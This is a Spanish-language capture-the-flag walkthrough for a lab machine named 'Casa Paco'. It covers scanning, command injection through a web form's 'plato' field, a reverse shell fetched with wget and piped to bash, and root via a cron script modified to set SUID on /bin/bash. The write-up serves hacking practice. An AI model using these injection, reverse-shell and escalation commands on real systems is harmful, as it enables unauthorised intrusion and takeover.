![casa paco](https://github.com/user-attachments/assets/afb60eba-1643-40a3-b32a-9298a0004abc)


Empezamos con un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 192.168.1.184**


<img width="665" alt="image" src="https://github.com/user-attachments/assets/81365189-d03b-4f5c-85a3-0be9dc3c5c27" />


Al entrar en la ip en nuestra URL encontramos que no podemos ver la web, esto pasa cuando necesitamos poner la ip de la máquina victima en nuestro archivo **/etc/hosts**


<img width="787" alt="image" src="https://github.com/user-attachments/assets/f772344e-14a9-4d1b-9eca-d49bbe634d7c" />
<img width="634" alt="image" src="https://github.com/user-attachments/assets/8508317c-de77-4b9c-9281-f99bcce1a078" />


Una vez puesto refrescamos nuestra web y veremos el siguiente front


<img width="784" alt="image" src="https://github.com/user-attachments/assets/2580268f-617e-44ac-a5e1-10573503ddab" />


Ahora seguimos con un **gobuster dir -u http://casapaco.thl  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x .php,html,txt,zip,jpg,png,py,sh**


<img width="398" alt="image" src="https://github.com/user-attachments/assets/552f004d-aa5e-41f3-a8c9-602bea012330" />


Revisamos **menu.html** y encontramos donde vemos dos botones, al ver los enlaces de cada uno, encontramos un directorio que pone, **llevar.php**


<img width="1086" alt="image" src="https://github.com/user-attachments/assets/a1da8ef5-79ce-45b1-bc4c-a25feb3fdb16" />
<img width="1014" alt="image" src="https://github.com/user-attachments/assets/54d57694-73e0-4392-999e-d8e86dbbd50b" />


tras revisar todos los directorios y no ver ninguna pista, lo que haremos es explotar el directorio **llevar.php**, para ello buscaremos como funciona esta web.


<img width="446" alt="image" src="https://github.com/user-attachments/assets/f91f1e07-4925-4517-b649-6676badcd630" />


Cuando ponemos algun comando de linux, en este caso probe con **Nombre: cocido** y **Plato: ls**, sale el siguiente mensaje


<img width="542" alt="image" src="https://github.com/user-attachments/assets/bd022a03-3262-4b40-81b5-f8d6f23972ba" />


Tras probar varios comandos, encuentro que si pongo **Nombre: id**, **Plato: id**, nos muestra el id del usuario, lo cual vuelvo a probar con otro **nombre: cocido**, **plato: id** nos muestra la id del usuario asi que la explotación viene dado por el campo **plato**


<img width="770" alt="image" src="https://github.com/user-attachments/assets/e7b777bd-6cff-4486-aaf0-cdbf18c8c420" />
<img width="600" alt="image" src="https://github.com/user-attachments/assets/6e50fbb5-6601-439a-8272-46d2cc08da7a" />


Así que lo explotaremos de la siguiente manera, primero pondremos nuestro equipo en escucha con **nc -lvnp 1234**


<img width="320" alt="image" src="https://github.com/user-attachments/assets/0bd549e5-27a1-4f0a-b65b-69511474e981" />


Tras realizar varios intentos de **reverse shell** sin exito, decidi listar lo que hay en el directorio , para ello en **nombre** puse cualquiera y en **plato: dir** mostrando el siguiente directorio **llevar1.php**


<img width="873" alt="image" src="https://github.com/user-attachments/assets/314372b1-2c88-4fca-b5ea-f2b3582c873c" />


Esto significa seguramente que **llevar.php** tiene seguridad y control de código 


<img width="651" alt="image" src="https://github.com/user-attachments/assets/809c8c87-0bc5-48f5-899a-014cc85d9e97" />


Bueno ya que estamos en burpsuite, haremos la reverse shell desde ahi, para ello creamos un archivo en kali , en mi caso , con el nombre de **exploit.php** y dentro pondre lo siguiente **/bin/bash -i >& /dev/tcp/192.168.1.151/1234 0>&1**, lo guardaré


<img width="445" alt="image" src="https://github.com/user-attachments/assets/b04d2d4a-b6ab-4a57-835f-49cca90b8642" />


Ahora ponemos nuestra kali a compartir recursos, **python3 -m http.server 8888** (debe estar en la misma ruta que el exploit.php)


<img width="269" alt="image" src="https://github.com/user-attachments/assets/521f701d-e34d-46a6-b8a2-99a096c999ef" />


Por otro lado, ponemos otra ventana de nuestra kali en escucha con **nc -lvnp 1234**


<img width="412" alt="image" src="https://github.com/user-attachments/assets/5b67653e-8e5c-43bb-82f0-6a07a99bd1b1" />


Ahora en burpsuite pondremos **name** lo que queramos, y en **dish=busybox wget -O- 192.168.1.151:8888/exploit.php|bash**


<img width="649" alt="image" src="https://github.com/user-attachments/assets/ccc5408d-fef6-4191-9826-e6ae63daf35d" />


Y ya tendremos acceso a la máquina


<img width="670" alt="image" src="https://github.com/user-attachments/assets/d63d3d7e-752e-42c0-9ee1-3106a206ec92" />


Ahora listaremos los usuarios **dir /home/**


<img width="725" alt="image" src="https://github.com/user-attachments/assets/884dd895-2a4c-4260-a2ad-7158010723df" />


Como tenemos acceso sin contraseña accederemos a este y veremos lo siguiente.


<img width="764" alt="image" src="https://github.com/user-attachments/assets/535db137-27b2-4adb-9286-e1200f5eb29b" />

Nos fijaremos en estos archivos uno es un **script** con el nombre de **fabada.sh** y otro un **log** propietario de **root**


<img width="622" alt="image" src="https://github.com/user-attachments/assets/161bef36-c7a5-41b4-8d0c-9d60ca7d00f5" />


abrimos el log.txt y observamos que escribe cada minuto


<img width="681" alt="image" src="https://github.com/user-attachments/assets/bc9b02e2-35ec-4d2c-ab89-453fa54632fb" />


Abrimos **fabada.sh** y vemos que escribe en el **log** así que la escalada de privilegios lo haremos por este archivo 


<img width="664" alt="image" src="https://github.com/user-attachments/assets/2e646928-aa6d-4e11-b421-a1a6a681aef9" />


Para la escalda haremos un **echo "chmod u+s /bin/bash" >> fabada.sh**, esperamos un minuto y ejecutamos **bash -p**


<img width="609" alt="image" src="https://github.com/user-attachments/assets/e3c94f21-dbe3-425f-b498-ab9d6c138fa6" />


Obteniendo las **flag** en /**home/pacogerente/user.txt y en /root/root.txt**


<img width="400" alt="image" src="https://github.com/user-attachments/assets/0d37d666-8c64-423a-a27f-2f27096d6742" />





























